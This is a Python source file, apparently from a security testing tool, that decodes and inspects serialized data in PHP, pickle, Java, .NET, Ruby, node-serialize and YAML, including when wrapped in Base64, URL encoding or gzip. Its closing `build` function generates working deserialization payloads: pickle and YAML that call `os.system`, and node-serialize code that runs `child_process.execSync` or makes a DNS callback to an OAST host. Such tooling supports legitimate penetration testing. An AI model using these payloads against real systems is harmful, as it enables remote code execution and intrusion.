def _ruby_names(d: bytes) -> Iterator[str]:
    for m in _RUBY_CLASS.finditer(d):
        name = d[m.end():m.end() + m[1][0] - 5]
        if re.fullmatch(rb"[A-Z]\w*(?:::[A-Z]\w*)*", name):
            yield _text(name)


def _json(d: bytes) -> Any:
    try:
        return json.loads(d)
    except (ValueError, RecursionError):
        return None


def _json_row(node: Any, path: list, name: str, _extra) -> dict:
    row: dict = {"path": path, "name": name}
    if isinstance(node, (dict, list)):
        return row | {"type": "object" if isinstance(node, dict) else "array", "count": len(node)}
    if isinstance(node, str) and node.startswith(_NODE_MARK):
        return row | {"type": "function", "value": _shown(node[len(_NODE_MARK):]), "called": node.rstrip("; \t\r\n").endswith(")")}
    return row | {"type": {str: "string", bool: "bool", type(None): "null"}.get(type(node), "number"),
                  "value": _shown(node if isinstance(node, str) else json.dumps(node))}


def _json_kids(node: Any, _above: tuple) -> Iterator[tuple]:
    for k, v in node.items() if isinstance(node, dict) else enumerate(node) if isinstance(node, list) else ():
        name = _shown(str(k), 200)
        yield name, name, None, v


# -- recognising it, also inside Base64, URL encoding and gzip -------------------------------------------------
def detect(d: bytes, cut: bool = False) -> Optional[str]:
    """The format these bytes are in, by how they begin (``FORMATS``). ``cut``: they are only the beginning of what there is."""
    if d[:4] == b"\xac\xed\0\5":
        return "java"
    if _BINARY_HEADER.match(d):
        return "dotnet"
    if d[:2] == b"\xff\1" and len(d) > 2:
        return "viewstate"
    if _RUBY_START.match(d):
        return "ruby"
    if d[:1] == b"\x80":
        return "pickle" if _is_pickle(d, cut) else None
    d = d.lstrip(b" \t\r\n")
    if _PHP_START.match(d):
        return "php"
    if d[:1] in (b"{", b"[") and b"$ND_FUNC$$_" in d and isinstance(_json(d), (dict, list)):
        return "node"
    if _YAML_HINT.search(d) and any(not _YAML_PLAIN.fullmatch(t) for t in _yaml_tags(d)):
        return "yaml"
    return "pickle" if _is_pickle(d, cut) else None


def _yaml_tags(d: bytes) -> list[str]:
    try:
        text = d.decode("utf-8")
    except UnicodeDecodeError:
        return []
    return _once(m[1] or m[2] for m in _YAML_TAG.finditer(text))


_BASE64 = re.compile(rb"[A-Za-z0-9+/_\-]+={0,2}")


class _TooLarge(SerialError):
    def __init__(self, start: bytes, most: int) -> None:
        super().__init__(f"it unpacks to more than {most} bytes", f"açılınca {most} bayttan büyük")
        self.start = start


def _unzip(d: bytes, wbits: int, most: int) -> Optional[bytes]:
    out = b""
    for _ in range(MAX_MEMBERS):                # a gzip file may be several, one after the other
        z = zlib.decompressobj(wbits)
        try:
            out += z.decompress(d, most + 1 - len(out))
        except zlib.error:
            _spend(len(out))
            return out or None
        if len(out) > most:
            _spend(len(out))
            raise _TooLarge(out, most)
        d = z.unused_data.lstrip(b"\0") if wbits == 31 else b""
        if not d:
            _spend(len(out))
            return out or None
    _spend(len(out))
    raise _TooLarge(out, most)


def _peel(d: bytes, most: int) -> Iterator[tuple[str, bytes]]:
    """What the bytes are when one wrapping is taken off: (its name, the bytes in it)."""
    if d[:2] == b"\x1f\x8b" and (out := _unzip(d, 31, most)):
        yield "gzip", out
    elif d[:1] == b"\x78" and len(d) > 2 and (d[0] << 8 | d[1]) % 31 == 0 and (out := _unzip(d, 15, most)):
        yield "zlib", out
    if re.search(rb"%[0-9A-Fa-f]{2}", d):
        # a form (and PHP's setcookie) writes a space as "+"; Base64 in it has a "+" of its own
        if b"+" in d and b"%20" not in d and detect(spaced := unquote_to_bytes(d.replace(b"+", b" "))):
            yield "form", spaced
        yield "url", unquote_to_bytes(d)
    text = b"".join(d.split())
    if len(text) >= 4 and _BASE64.fullmatch(text) and len(text.rstrip(b"=")) % 4 != 1:
        plain = text.rstrip(b"=")
        url = b"-" in plain or b"_" in plain
        name = ("base64url" if url else "base64") + ("" if len(text) % 4 == 0 else "-unpadded")
        yield name, base64.b64decode(plain.translate(bytes.maketrans(b"-_", b"+/")) + b"=" * (-len(plain) % 4))


def _parsed(fmt: str, d: bytes) -> Any:
    """A PHP value with what follows it, or the SerialError that says why it cannot be read. None for the other formats."""
    if fmt != "php":
        return None
    try:
        return _php_read(d.lstrip(b" \t\r\n"))
    except SerialError as exc:
        return exc


def unwrap(d: bytes, most: int = MAX_INPUT) -> tuple[Optional[str], list[str], bytes, Any]:
    """(format or None, the wrappings from the outside in, the bytes in them, ``_parsed``)."""
    second = None
    todo = [([], d)]
    while todo:
        layers, data = todo.pop()
        if fmt := detect(data):
            got = _parsed(fmt, data)
            if not isinstance(got, SerialError):
                return fmt, layers, data, got
            second = second or (fmt, layers, data, got)
        elif len(layers) < MAX_LAYERS:
            todo += reversed([([*layers, name], inner) for name, inner in _peel(data, most)])
    return second or (None, [], d, None)


def _wrap(d: bytes, layers: list[str]) -> bytes:
    for name in reversed(layers):
        if name in ("gzip", "zlib"):
            d = gzip.compress(d, mtime=0) if name == "gzip" else zlib.compress(d)
        elif name in ("url", "form"):
            d = (quote if name == "url" else quote_plus)(d, safe="").encode("ascii")
        else:
            d = (base64.urlsafe_b64encode if name.startswith("base64url") else base64.b64encode)(d)
            d = d.rstrip(b"=") if name.endswith("-unpadded") else d
    return d


def forms(d: bytes, layers: Optional[list[str]] = None) -> dict:
    """The bytes as they can be put into a request. ``raw`` is None when they are no text; ``wrapped``: in the wrappings they
    came in."""
    try:
        raw: Optional[str] = d.decode("utf-8")
    except UnicodeDecodeError:
        raw = None
    out = {"raw": raw, "base64": base64.b64encode(d).decode(), "base64url": base64.urlsafe_b64encode(d).decode().rstrip("="),
           "url": quote(d, safe="")}
    if layers and (whole := _wrap(d, layers)).isascii():
        out["wrapped"] = whole.decode("ascii")
    return out


def _bytes(text: str) -> bytes:
    data = text.encode("utf-8", "surrogatepass")
    if len(data) > MAX_INPUT:
        raise SerialError(f"larger than {MAX_INPUT} bytes", f"{MAX_INPUT} bayttan büyük")
    return data


def read(text: str, edits: Optional[list[dict]] = None) -> dict:
    """What serialized data in ``text`` holds. With ``edits`` (PHP only) the edited value is what is shown, and ``forms`` has it."""
    fmt, layers, data, parsed = unwrap(_bytes(text))
    if fmt is None:
        raise SerialError("no serialized data was recognised (PHP serialize, pickle, Java, .NET, Ruby Marshal, node-serialize, YAML tags)",
                          "serileştirilmiş veri tanınmadı (PHP serialize, pickle, Java, .NET, Ruby Marshal, node-serialize, YAML etiketleri)")
    if edits and fmt != "php":
        raise SerialError(f"only PHP serialize can be edited; this is {FORMATS[fmt]}", f"yalnız PHP serialize düzenlenir; bu {FORMATS[fmt]}")
    out: dict = {"format": fmt, "format_name": FORMATS[fmt], "version": None, "layers": layers, "size": len(data), "classes": [],
                 "rows": [], "rows_left_out": False, "error": None}
    notes: list[str] = []
    rows: Iterator[dict] = iter(())
    if fmt == "php":
        lead = data[:len(data) - len(data.lstrip(b" \t\r\n"))]
        if isinstance(parsed, SerialError):
            if edits:
                raise parsed
            out |= {"error": str(parsed), "error_tr": parsed.tr}
            out["classes"] = _once(_text(m[1]) for m in re.finditer(rb'[OC]:\+?\d+:"([^"]{1,200})"', data))
        else:
            root, rest = parsed
            if edits:
                out["edited"] = [_php_edit(root, e) for e in edits]
                data = lead + _php_write(root) + rest
                root, rest = _php_read(data[len(lead):])        # what is given out was read back
                out |= {"size": len(data), "forms": forms(data, layers)}
            nodes = list(_php_all(root))
            kinds = {n.kind for n in nodes}
            out["classes"] = _once(_text(n.cls or n.data.partition(b":")[0]) for n in nodes if n.cls or n.kind == "enum")
            notes += ["trailing"] * bool(rest.strip()) + ["custom_refs"] * ("custom" in kinds and bool(kinds & {"ref", "sameobject"}))
            rows = _walk(_php_row, _php_kids, root)
    elif fmt == "pickle":
        p = _pickle_read(data if data[:1] == b"\x80" else data.lstrip(b" \t\r\n"))
        out |= {"version": f"protocol {p['protocol']}", "classes": _once(_safe(n) for n in p["names"])}
        out["calls"] = [{"callable": _shown(name, 200), "args": [_shown(a.text or a.kind, 300) for a in args[:20]]} for name, args in p["calls"]]
        if p["error"]:
            out |= {"error": f"the pickle breaks off: {p['error']}", "error_tr": f"pickle yarıda kesiliyor: {p['error']}"}
        notes += ["calls"] * bool(p["calls"]) + ["trailing"] * (p["end"] is not None and bool(data.lstrip(b" \t\r\n")[p["end"]:].strip()))
        rows = _walk(_py_row, _py_kids, p["root"]) if p["root"] else rows
    elif fmt == "node":
        rows = _walk(_json_row, _json_kids, _json(data))
    elif fmt == "yaml":
        out["classes"] = _yaml_tags(data)
    else:
        names = {"java": _java_names, "ruby": _ruby_names}.get(fmt, _dotnet_names)
        out |= {"classes": _once(names(data)), "version": {"java": "stream version 5", "ruby": "4.8", "dotnet": "1.0", "viewstate": "marker FF 01"}[fmt]}
        notes += ["external"] * (fmt != "ruby") + ["viewstate_mac"] * (fmt == "viewstate")
    room = MAX_SHOWN
    for row in rows:
        room -= sum(map(len, row["path"])) + len(row.get("value") or "")
        if len(out["rows"]) >= MAX_ROWS or room < 0 and out["rows"]:
            out["rows_left_out"] = True
            break
        out["rows"].append(row)
    out["notes"] = [{"code": n, "text": NOTES[n]} for n in notes]
    return out


# -- what a request carries, for the agent policy ----------------------------------------------------------------
_RUN = re.compile(rb"[\x20-\x7e]{6,}")
_VERSION = re.compile(rb"Version=\d+(?:\.\d+){1,3}")
_B64 = rb"[A-Za-z0-9+/_\-]"
# How data begins that may be serialized: a cheap look before everything else. The last two: Base64 (also in lines) and URL encoding.
_WORTH = re.compile(rb"[aOCEsS]:\+?\d|N;|[bid]:[-+.\d]|[c(\]})]|\x80|\xac\xed|\xff\x01|\x04\x08|\0|\x1f\x8b|\x78"
                    rb"|[NIJKMLFSTUBCVXG\x88-\x8f\x95\x96](?=[^\0-\x1f\x80-\xff]*[\0-\x1f\x80-\xff])|[\[{].*\$ND_FUNC"
                    rb"|(?=.{12})(?:" + _B64 + rb"++\s*+)++[=\s]*+\Z|[^%]*+%[0-9A-Fa-f]{2}", re.S)
# Base64 of the same beginnings inside a longer text (Bearer ..., "...", data.signature, a JSON or XML value)
_TOKEN = re.compile(rb"[gHreBATYQKcXfI/](?<![A-Za-z0-9].)(?:(?<=g)A[A-X]|(?<=r)O0AB|(?<=H)4sI|(?<=e)(?:[JNAF]|yJ)|(?<=B)Ah|(?<=/)wE|(?<=A)AEAAAD"
                    rb"|(?<=T)zo|(?<=Y)(?:To|[23])|(?<=Q)zo|(?<=c)zo|(?<=K)[EFG]|(?<=X)X|(?<=f)X|(?<=I)SE)" + _B64 + rb"{6,}+(?:[\r\n]+[ \t]*" + _B64 + rb"++)*+")
MAX_TOKENS = 5000


def _strings(root: Any, kids) -> Iterator[tuple[str, Any]]:
    """[(name, leaf)] of a tree. A value in a list, or under a key such as ``$in``, has the name of what it is in; a key that
    can be an address is a value too."""
    todo = [("", root)]
    while todo:
        name, node = todo.pop()
        if (items := kids(node)) is None:
            yield name, node
            continue
        for key, v in items:
            if ":" in key or "/" in key:
                yield "command", key
            todo.append(((name or key) if _INNER_KEY.fullmatch(key) else key, v))


_INNER_KEY = re.compile(r"\$.*|\d*", re.S)


def _content(fmt: str, data: bytes, parsed: Any, limit: int) -> tuple[list[tuple[str, str]], bool, int, str]:
    """(the texts, all of them?, how many of them, from the first, can be serialized data of their own, what is left to be
    searched for Base64 only). The others would be taken for the same format again: lines of YAML, PHP that cannot be read."""
    out: list[tuple[str, str]] = []
    own, rest, whole = None, b"", True
    if fmt == "php" and not isinstance(parsed, SerialError):
        values, after = [parsed[0]], parsed[1]
        for _ in range(50):                 # more values one after the other
            got = _parsed(fmt, after) if _PHP_START.match(after.lstrip(b" \t\r\n")) else None
            if not got or isinstance(got, SerialError):
                break
            values.append(got[0])
            after = got[1]
        else:
            whole = not _PHP_START.match(after.lstrip(b" \t\r\n"))
        for root in values:
            for name, v in _strings(root, lambda n: None if n.items is None else [(_exact(_php_name(k)[0]), x) for k, x in n.items]):
                if isinstance(v, str):
                    out.append((name, v))
                elif v.data or v.kind == "int":
                    out.append(("command" if v.kind == "custom" or v is root else name, _exact(v.data) if v.data else v.num.decode("ascii")))
        own = len(out)
        if after.strip():
            out.append(("command", _exact(after)))
            if _PHP_START.match(after.lstrip(b" \t\r\n")):
                rest = after
            else:
                own += 1
    elif fmt == "pickle":
        p = _pickle_read(data if data[:1] == b"\x80" else data.lstrip(b" \t\r\n"))
        out = p["pairs"] + [("command", s) for s in p["strings"]]
        if p["error"] == _TOO_MANY:
            return out[:limit], False, 0, ""
    elif fmt == "node":
        for name, v in _strings(_json(data), lambda n: n.items() if isinstance(n, dict) else [("", x) for x in n] if isinstance(n, list) else None):
            if v is not None and not isinstance(v, bool):
                out.append(("command" if isinstance(v, str) and v.startswith(_NODE_MARK) else name, v if isinstance(v, str) else str(v)))
    elif fmt == "yaml":
        out, own, rest = [("command", line) for line in _text(data).splitlines()], 0, data
    else:
        # A ViewState can hold thousands of labels: only what can be an address, several in one text. A text stands behind its
        # length, which can look like its first letter: so also without that. An assembly's version is no address.
        lines, size = [], 0
        for m in _RUN.finditer(_VERSION.sub(b"", data)):
            if re.search(rb"[.:/]", m[0]):
                run = m[0].decode("ascii")
                if lines and size + 2 * len(run) > 4000:
                    out.append(("command", "\n".join(lines)))
                    lines, size = [], 0
                lines += [run, run[1:]]
                size += 2 * len(run) + 2
        out += [("command", "\n".join(lines))] if lines else []
        if isinstance(parsed, SerialError):
            if parsed.limit:            # PHP that is only too large for this reader
                return out[:limit], False, 0, ""
            own, rest = 0, data
    room = 1 << 20              # characters: a pickle can give one large text a thousand names
    for n, (_name, v) in enumerate(out):
        room -= len(v)
        if n >= limit or room < 0 and n:
            return out[:n], False, 0, ""
    _spend((1 << 20) - room)
    return out, whole, len(out) if own is None else own, _exact(rest)


# What may be a wrapping of its own: gzip, zlib, URL encoding, nothing but Base64
_WRAPPED = re.compile(rb"\x1f\x8b|\x78[\x01\x5e\x9c\xda]|[\w.\-~+/]{0,1000}%[0-9A-Fa-f]{2}|(?:" + _B64 + rb"++\s*+)++[=\s]*+\Z")


def inner(value, most: int = 1 << 18, limit: int = MAX_VALUES, tokens: bool = True, whole: bool = True) -> tuple[
        list[tuple[str, str]], bool, list[tuple[str, str, bool]]]:
    """([(name, text)] in serialized data, was all of it read?, [(name, text, ``whole``)] to look into in the same way). A text
    that code may get (an argument, a string without a name) is called ``command``. ``whole``: the value itself can be such data;
    ``tokens``: Base64 inside a longer text can. Nothing for a value that is no such data."""
    data = value if isinstance(value, bytes) else octets(value)
    out: list[tuple[str, str]] = []
    again: list[tuple[str, str, bool]] = []
    if len(data) < 6:
        return out, True, again
    read_, start = True, data.strip(b" \t\r\n")

    def look(d: bytes) -> bool:
        nonlocal read_
        try:
            fmt, _layers, d, parsed = unwrap(d, most)
        except _TooLarge as exc:            # what is seen to be something else (a large JSON text) is no matter
            begin = exc.start.lstrip(b" \t\r\n")
            read_ = read_ and not (_WRAPPED.match(begin) or detect(exc.start, cut=True))
            return True
        if fmt is None:
            return False
        got, all_, own, rest = _content(fmt, d, parsed, limit - len(out))
        out.extend(got)
        again.extend((name, text, True) for name, text in got[:own])
        if rest:
            again.append(("command", rest, False))
        read_ = read_ and all_
        return True
    tried = whole and bool(_WORTH.match(start) or _YAML_HINT.search(data))
    if not (tried and look(data)) and tokens:
        size = len(start.rstrip(b"= \t\r\n"))
        for n, m in enumerate(_TOKEN.finditer(data)):
            if n >= MAX_TOKENS or len(out) >= limit:
                return out, False, again
            if tried and len(m[0]) == size:         # that was the whole value
                break
            _spend(20 * A_VALUE)
            token = b"".join(m[0].split())
            look(token[:-1] if len(token) % 4 == 1 else token)
    return out, read_, again


# -- building test data ------------------------------------------------------------------------------------------
PROOFS = ("delay", "callback", "command")
_HOST = re.compile(r"(?=.{1,253}\Z)[A-Za-z0-9](?:[A-Za-z0-9\-]*[A-Za-z0-9])?(?:\.[A-Za-z0-9](?:[A-Za-z0-9\-]*[A-Za-z0-9])?)+")


def callback_host(text: str) -> str:
    """The host of an OAST address, given as a name or as a URL."""
    host = re.sub(r"^[a-z]+://", "", text.strip(), flags=re.I).partition("/")[0].partition(":")[0]
    if not _HOST.fullmatch(host):
        raise SerialError("callback must be an OAST host name such as abc.oast.pro", "geri çağrı bir OAST adresi olmalı, örneğin abc.oast.pro")
    return host


def _pickle_text(module: str, name: str, arg: Any) -> bytes:
    """A protocol 0 pickle (plain ASCII, read by every Python) that calls one function with one argument."""
    if isinstance(arg, int):
        value = b"I%d\n" % arg
    else:           # raw-unicode-escape, as pickle writes it, but without a byte that is no ASCII
        value = b"V" + re.sub(r"[^ -\[\]-~]", lambda m: f"\\u{ord(m[0]):04x}" if ord(m[0]) < 1 << 16 else f"\\U{ord(m[0]):08x}", arg).encode("ascii") + b"\n"
    return b"c%s\n%s\n(%stR." % (module.encode(), name.encode(), value)


def build(fmt: str, *, class_name: str = "", fields: Optional[dict] = None, proof: str = "delay", seconds: int = 5, callback: str = "",
          command: str = "") -> dict:
    """Test data as text. ``php``: an object of ``class_name`` with ``fields``. ``pickle`` / ``yaml`` / ``node``: data that, when
    it is loaded, waits ``seconds``, looks up the name ``callback`` or runs ``command``."""
    if fmt == "php":
        data = _php_write(_php_from({**(fields or {}), "@class": class_name}))
        return {"format": fmt, "forms": forms(data)}
    if fmt not in ("pickle", "yaml", "node"):
        hint = f". {NOTES['external']}" if fmt in FORMATS else ""
        raise SerialError(f"cannot build {_clip(fmt, 40)!r}; use php, pickle, yaml or node{hint}",
                          f"{_clip(fmt, 40)!r} kurulamaz; php, pickle, yaml ya da node kullan" + (
                              ". Bu tür yalnız tanınır: veriyi kendi aracınla üretip gönder" if hint else ""))
    if class_name or fields and fmt != "node":
        raise SerialError("class_name is for php, fields are for php and node", "sınıf adı php, alanlar php ve node içindir")
    if proof not in PROOFS:
        raise SerialError("proof must be delay, callback or command", "kanıt delay, callback ya da command olmalı")
    if proof == "delay" and not 0 <= seconds <= MAX_DELAY_S:
        raise SerialError(f"seconds must be 0 to {MAX_DELAY_S}", f"saniye 0 ile {MAX_DELAY_S} arasında olmalı")
    if proof == "command" and (not command.strip() or len(command) > 4000):
        raise SerialError("command must be 1 to 4000 characters", "komut 1 ile 4000 karakter arasında olmalı")
    host = callback_host(callback) if proof == "callback" else ""
    if fmt == "node":
        quoted = json.dumps(command)
        code = {"delay": f"Atomics.wait(new Int32Array(new SharedArrayBuffer(4)),0,0,{seconds * 1000})",
                "callback": f"require('dns').lookup('{host}',function(){{}})",
                "command": f"try{{return require('child_process').execSync({quoted}).toString()}}catch(e){{return String(e)}}"}[proof]
        # the parentheses at the end are what makes unserialize() run it
        data = json.dumps({**(fields or {}), "x": f"{_NODE_MARK}function(){{{code}}}()"}).encode("ascii")
    else:
        module, name, arg = {"delay": ("time", "sleep", seconds), "callback": ("socket", "gethostbyname", host),
                             "command": ("os", "system", command)}[proof]
        data = _pickle_text(module, name, arg) if fmt == "pickle" else (
            f"!!python/object/apply:{module}.{name} [{json.dumps(arg, ensure_ascii=False)}]".encode("utf-8", "replace"))
    return {"format": fmt, "proof": proof, "forms": forms(data)}
